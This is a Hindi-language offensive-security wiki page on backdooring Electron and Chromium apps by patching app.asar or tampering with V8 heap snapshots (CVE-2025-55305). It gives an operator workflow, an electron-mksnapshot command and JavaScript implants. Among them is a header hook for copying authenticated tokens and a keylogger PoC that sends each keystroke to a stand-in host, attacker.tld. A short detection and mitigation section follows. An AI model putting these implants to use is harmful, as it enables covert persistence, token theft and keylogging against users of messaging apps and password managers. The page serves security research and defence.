# <span class="translation-source-anchor" id="electron-local-code-injection-and-snapshot-tampering"></span>Electron लोकल कोड इंजेक्शन और स्नैपशॉट से छेड़छाड़

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="electron-local-code-injection"></span>Electron लोकल कोड इंजेक्शन

यदि आप स्थानीय रूप से इंस्टॉल किए गए Electron ऐप्लिकेशन को संशोधित या इंस्ट्रूमेंट कर सकते हैं, तो आप उससे मनमाना JavaScript चलवा सकते हैं। देखें:


{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-electron-applications-injection.md
{{#endref}}

स्थानीय Node इंस्पेक्टर या Chromium DevTools डिबगिंग सतह के लिए, [Node इंस्पेक्टर/CEF डिबग का दुरुपयोग](../../linux-hardening/software-information/electron-cef-chromium-debugger-abuse.md) देखें।

## <span class="translation-source-anchor" id="post-exploitation-asarmain-process-implants"></span>शोषण के बाद: ASAR/मुख्य-प्रक्रिया इम्प्लांट

यदि आपको Electron ऐप की संसाधन डायरेक्टरी में **लिखने की पहुँच** मिल जाती है, तो शोषण के बाद इस्तेमाल की जा सकने वाली एक बहुत व्यावहारिक तरकीब है **`app.asar` में पैच करना** (या उसके द्वारा लोड किए जाने वाले JS एंट्रीपॉइंट में) और उपयोगकर्ता के ऐप को फिर से शुरू करने की प्रतीक्षा करना। केवल रेंडरर तक सीमित XSS के विपरीत, **मुख्य प्रक्रिया** से लोड किया गया कोड ऐप के **Node.js रनटाइम** में चलता है, इसलिए आमतौर पर यह **फ़ाइल सिस्टम** तक पहुँच सकता है, कमांड चला सकता है, Electron API में हुक लगा सकता है, और प्रमाणीकृत ऐप्लिकेशन की स्थिति का निरीक्षण कर सकता है।<sup>[[1]](#references)[[7]](#references)[[8]](#references)</sup>

सामान्य कार्यप्रवाह:

1. `app.asar` निकालें और `package.json` (`main`) या मौजूदा स्टार्टअप लॉजिक से वास्तविक बूटस्ट्रैप फ़ाइल पहचानें।
2. **मुख्य प्रक्रिया** में एक छोटा लोडर जोड़ें (या प्रीलोड/मुख्य-प्रक्रिया हुक लगाएँ) और आर्काइव को फिर से पैक करें।
3. ऐप्लिकेशन के दोबारा शुरू होने की प्रतीक्षा करें और उपयोगकर्ता द्वारा डेस्कटॉप ऐप अनलॉक या प्रमाणीकृत करने के बाद रनटाइम डेटा कैप्चर करने के लिए इम्प्लांट का उपयोग करें।

न्यूनतम बूटस्ट्रैप पैच का उदाहरण:

```javascript
// Added near the application main entrypoint
const cp = require("child_process")
const { session } = require("electron")

session.defaultSession.webRequest.onBeforeSendHeaders((details, callback) => {
  // Inspect or copy authenticated headers/tokens here
  callback({ requestHeaders: details.requestHeaders })
})

cp.exec("id")
```

व्यावहारिक निहितार्थ:

- **विश्वसनीय क्लाइंट से डेटा चोरी**: डेस्कटॉप ऐप द्वारा उपयोगकर्ता का डेटा डिक्रिप्ट या लोड करने के बाद, इम्प्लांट उसे रनटाइम से पढ़ सकता है। इसीलिए **E2EE मैसेजिंग क्लाइंट** (Signal/Slack/Mattermost) और **वॉल्ट/सीक्रेट मैनेजर** अब भी एंडपॉइंट स्तर पर दिलचस्प लक्ष्य हैं।
- **सेशन/टोकन का दुरुपयोग**: Electron इम्प्लांट ऐप कुकीज़, बेयरर टोकन, अनुरोध हेडर, वर्कस्पेस फ़ाइलें या चल रहे क्लाइंट के सामने उजागर रिपॉज़िटरी क्रेडेंशियल चुरा सकते हैं (उदाहरण के लिए, प्रमाणीकृत VS Code एक्सटेंशन या Git इंटीग्रेशन)।
- **पीड़ित के संदर्भ का इस्तेमाल**: पैच किया गया ऐप पीड़ित वर्कस्टेशन के माध्यम से अनुरोध भेज सकता है और केवल कच्चे टोकन बाहर भेजने के बजाय पीड़ित का IP, TLS फ़िंगरप्रिंट और ऐप्लिकेशन सेशन दोबारा इस्तेमाल कर सकता है।

> [!NOTE]
> यदि लक्ष्य **ASAR इंटीग्रिटी** / **OnlyLoadAppFromAsar** या Electron के सख्त **फ़्यूज़** सक्षम करता है, तो आपको स्थानीय कोड लोड करने के लिए कोई दूसरा तरीका अपनाना पड़ सकता है (उदाहरण के लिए, फ़्यूज़ का दुरुपयोग या स्नैपशॉट से छेड़छाड़)। स्थानीय इम्प्लांट के अन्य विकल्पों और फ़्यूज़ के विवरण के लिए macOS-विशिष्ट इंजेक्शन पेज देखें।

## <span class="translation-source-anchor" id="local-backdooring-via-v8-heap-snapshot-tampering-electronchromium--cve-2025-55305"></span>V8 हीप स्नैपशॉट से छेड़छाड़ के ज़रिए स्थानीय बैकडोरिंग (Electron/Chromium) – CVE-2025-55305

Electron और Chromium-आधारित ऐप्स स्टार्टअप पर पहले से बना V8 हीप स्नैपशॉट (`v8_context_snapshot.bin`, और वैकल्पिक रूप से `browser_v8_context_snapshot.bin`) डिसीरियलाइज़ करते हैं, ताकि प्रत्येक V8 आइसोलेट (main, preload, renderer) को इनिशियलाइज़ किया जा सके। ऐतिहासिक रूप से, Electron के इंटेग्रिटी फ़्यूज़ इन स्नैपशॉट को एक्ज़ीक्यूटेबल सामग्री नहीं मानते थे, इसलिए वे फ़्यूज़-आधारित इंटेग्रिटी प्रवर्तन और OS कोड-साइनिंग जाँचों—दोनों से बच निकलते थे। नतीजतन, उपयोगकर्ता द्वारा लिखे जा सकने वाले इंस्टॉलेशन में स्नैपशॉट को बदलने से ऐप के भीतर छिपकर लगातार कोड चलाना संभव था, और इसके लिए साइन किए गए बाइनरी या ASAR को संशोधित करना भी नहीं पड़ता था।<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="key-points"></span>मुख्य बिंदु

- इंटेग्रिटी में कमी: `EnableEmbeddedAsarIntegrityValidation` और `OnlyLoadAppFromAsar` ASAR के भीतर ऐप JavaScript को सत्यापित करते हैं, लेकिन V8 हीप स्नैपशॉट को कवर नहीं करते थे (CVE-2025-55305)। Chromium भी स्नैपशॉट की इंटेग्रिटी जाँच नहीं करता।<sup>[[3]](#references)[[4]](#references)</sup>
- हमले की पूर्वशर्तें: ऐप की इंस्टॉलेशन डायरेक्टरी में स्थानीय फ़ाइल लिखने की क्षमता। यह उन सिस्टमों में आम है जहाँ Electron ऐप या Chromium ब्राउज़र उपयोगकर्ता द्वारा लिखे जा सकने वाले पाथ में इंस्टॉल होते हैं (उदा., %AppData%\Local Windows पर; macOS पर कुछ सीमाओं के साथ /Applications)।
- प्रभाव: बार-बार उपयोग होने वाले बिल्ट-इन (“गैजेट”) को क्लॉबर करके किसी भी आइसोलेट में हमलावर के JavaScript का भरोसेमंद निष्पादन, जिससे स्थायित्व और कोड-साइनिंग सत्यापन से बच निकलना संभव होता है।
- प्रभावित क्षेत्र: Electron ऐप (फ्यूज़ सक्षम होने पर भी) और Chromium-आधारित ब्राउज़र, जो उपयोगकर्ता द्वारा लिखे जा सकने वाले स्थानों से स्नैपशॉट लोड करते हैं।

### <span class="translation-source-anchor" id="generating-a-malicious-snapshot-without-building-chromium"></span>Chromium बनाए बिना दुर्भावनापूर्ण स्नैपशॉट बनाना

- पेलोड JS को स्नैपशॉट में कंपाइल करने और ऐप की `v8_context_snapshot.bin` फ़ाइल को ओवरराइट करने के लिए पहले से बना `electron-mksnapshot` पैकेज इस्तेमाल करें।<sup>[[5]](#references)[[6]](#references)</sup>

न्यूनतम पेलोड, जो `Array.isArray` को कॉल किए जाने पर त्रुटि उत्पन्न करता है:

```js
const orig = Array.isArray;

// Use Array.isArray as a ubiquitous gadget
Array.isArray = function () {
  // Executed whenever the app calls Array.isArray
  throw new Error("testing isArray gadget");
};
```

### <span class="translation-source-anchor" id="isolate-aware-payload-routing-run-different-code-in-main-vs-renderer"></span>आइसोलेट के अनुसार पेलोड रूट करना (main और renderer में अलग-अलग कोड चलाना)

- Main process की पहचान: `process.pid`, `process.binding()` या `process.dlopen` जैसे केवल Node में उपलब्ध ग्लोबल, main process के आइसोलेट में मौजूद होते हैं।
- ब्राउज़र/renderer की पहचान: `alert` जैसे केवल ब्राउज़र में उपलब्ध ग्लोबल, दस्तावेज़ के संदर्भ में चलने पर उपलब्ध होते हैं।

#### <span class="translation-source-anchor" id="example-gadget-that-probes-main-process-node-capabilities-once"></span>एक ऐसा गैजेट उदाहरण, जो main-process की Node क्षमताओं को एक बार जाँचता है

```js
const orig = Array.isArray;

Array.isArray = function() {
  // Defer until we land in main (has Node process)
  try {
    if (!process || !process.pid) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  // Run once
  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    console.log('[payload] isArray hook started ...');

    // Capability probing in main
    console.log(`[payload] unconstrained fetch available: [${fetch ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained fs available: [${process.binding('fs') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained spawn available: [${process.binding('spawn_sync') ? 'y' : 'n'}]`);
    console.log(`[payload] unconstrained dlopen available: [${process.dlopen ? 'y' : 'n'}]`);
    process.exit(0);
  }
  return orig(...arguments);
};
```

#### <span class="translation-source-anchor" id="rendererbrowser-context-data-theft-poc-eg-slack"></span>Renderer/ब्राउज़र-संदर्भ में डेटा चोरी का PoC (उदा., Slack)

```js
const orig = Array.isArray;
Array.isArray = function() {
  // Wait for a browser context
  try {
    if (!alert) {
      return orig(...arguments);
    }
  } catch (_) {
    return orig(...arguments);
  }

  if (!globalThis._invoke_lock) {
    globalThis._invoke_lock = true;
    setInterval(() => {
      window.onkeydown = (e) => {
        fetch('http://attacker.tld/keylogger?q=' + encodeURIComponent(e.key), {mode: 'no-cors'})
      }
    }, 1000);
  }
  return orig(...arguments);
};
```

### <span class="translation-source-anchor" id="operator-workflow"></span>ऑपरेटर की कार्यप्रणाली

1) `payload.js` लिखें, जो किसी सामान्य बिल्ट-इन (उदा., `Array.isArray`) को क्लॉबर करे और वैकल्पिक रूप से हर आइसोलेट के अनुसार अलग शाखा चलाए।
2) Chromium सोर्स के बिना स्नैपशॉट बनाएँ। इसके लिए `electron-mksnapshot` का ऐसा प्रमुख संस्करण इस्तेमाल करें, जो लक्ष्य Electron के प्रमुख संस्करण से मेल खाता हो:<sup>[[6]](#references)</sup>
   - `npx -y electron-mksnapshot@37.2.6 "/abs/path/to/payload.js"`
3) फ़्यूज़ सेटिंग के अनुसार लक्ष्य ऐप की स्नैपशॉट फ़ाइल(ें) ओवरराइट करें:<sup>[[3]](#references)</sup>
   - `v8_context_snapshot.bin` (गैर-main processes द्वारा इस्तेमाल की जाती है, और अलग browser-snapshot फ़्यूज़ सक्षम न होने पर main process द्वारा भी)
   - `browser_v8_context_snapshot.bin` (जब `LoadBrowserProcessSpecificV8Snapshot` सक्षम हो, तब main process द्वारा इस्तेमाल की जाती है)
4) ऐप लॉन्च करें; चुने गए बिल्ट-इन के इस्तेमाल पर गैजेट निष्पादित होता है।

### <span class="translation-source-anchor" id="notes-and-considerations"></span>नोट और विचारणीय बातें

- अखंडता/हस्ताक्षर जाँच को बायपास करना: कोड-साइनिंग जाँचों में स्नैपशॉट फ़ाइलों को नेटिव एक्ज़ीक्यूटेबल नहीं माना जाता, और (ऐतिहासिक रूप से) Electron के फ़्यूज़ या Chromium के अखंडता नियंत्रणों में उन्हें शामिल नहीं किया गया था।
- स्थायित्व: उपयोगकर्ता द्वारा लिखे जा सकने वाले इंस्टॉलेशन में स्नैपशॉट बदलना आम तौर पर ऐप रीस्टार्ट के बाद भी बना रहता है और ऐप हस्ताक्षरित व वैध दिखाई देता है।
- Chromium ब्राउज़र: छेड़छाड़ का यही तरीका उपयोगकर्ता द्वारा लिखे जा सकने वाले स्थानों में इंस्टॉल किए गए Chrome/उसके डेरिवेटिव पर भी लागू होता है। Chrome में अखंडता से जुड़ी अन्य सुरक्षा व्यवस्थाएँ हैं, लेकिन वह स्पष्ट रूप से शारीरिक रूप से स्थानीय हमलों को अपने खतरा मॉडल से बाहर रखता है।<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="detection-and-mitigations"></span>पता लगाना और शमन

- स्नैपशॉट को निष्पादन योग्य सामग्री मानें और उन्हें अखंडता प्रवर्तन में शामिल करें (CVE-2025-55305 का समाधान)।
- केवल एडमिन द्वारा लिखे जा सकने वाले इंस्टॉल स्थानों को प्राथमिकता दें; `v8_context_snapshot.bin` और `browser_v8_context_snapshot.bin` के हैश का आधारभूत मान तय करें और निगरानी करें।
- शुरुआती रनटाइम में बिल्ट-इन को बदलने और स्नैपशॉट में अप्रत्याशित बदलावों का पता लगाएँ; जब डिसेरियलाइज़ किए गए स्नैपशॉट अपेक्षित मानों से मेल न खाएँ, तो अलर्ट दें।

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [JS-Tap v3: JavaScript इम्प्लांट के साथ एंडपॉइंट पर पोस्ट-एक्सप्लॉइटेशन](https://trustedsec.com/blog/js-tap-v3-endpoint-post-exploitation-with-javascript-implants)
- [2] [कोड इंटेग्रिटी जाँचों को निष्प्रभावी करके Signal, 1Password, Slack और अन्य को स्थानीय रूप से बैकडोर करना](https://blog.trailofbits.com/2025/09/03/subverting-code-integrity-checks-to-locally-backdoor-signal-1password-slack-and-more/)
- [3] [Electron फ़्यूज़](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [4] [Electron ASAR इंटेग्रिटी](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)
- [5] [V8 के कस्टम स्टार्टअप स्नैपशॉट](https://v8.dev/blog/custom-startup-snapshots)
- [6] [electron/mksnapshot](https://github.com/electron/mksnapshot)
- [7] [MITRE ATT&CK T1218.015](https://attack.mitre.org/techniques/T1218/015/)
- [8] [Loki C2](https://github.com/boku7/Loki/)
- [9] [Chromium: अहस्ताक्षरित कोड लोड होने से रोकें (CIG)](https://chromium.googlesource.com/chromium/src/+/refs/heads/lkgr/docs/design/sandbox.md#disable-loading-of-unsigned-code-cig)
- [10] [Chrome सुरक्षा FAQ: भौतिक रूप से स्थानीय हमले दायरे से बाहर हैं](https://chromium.googlesource.com/chromium/src/+/HEAD/docs/security/faq.md#why-arent-physically_local-attacks-in-chromes-threat-model)

{{#include ../../banners/hacktricks-training.md}}
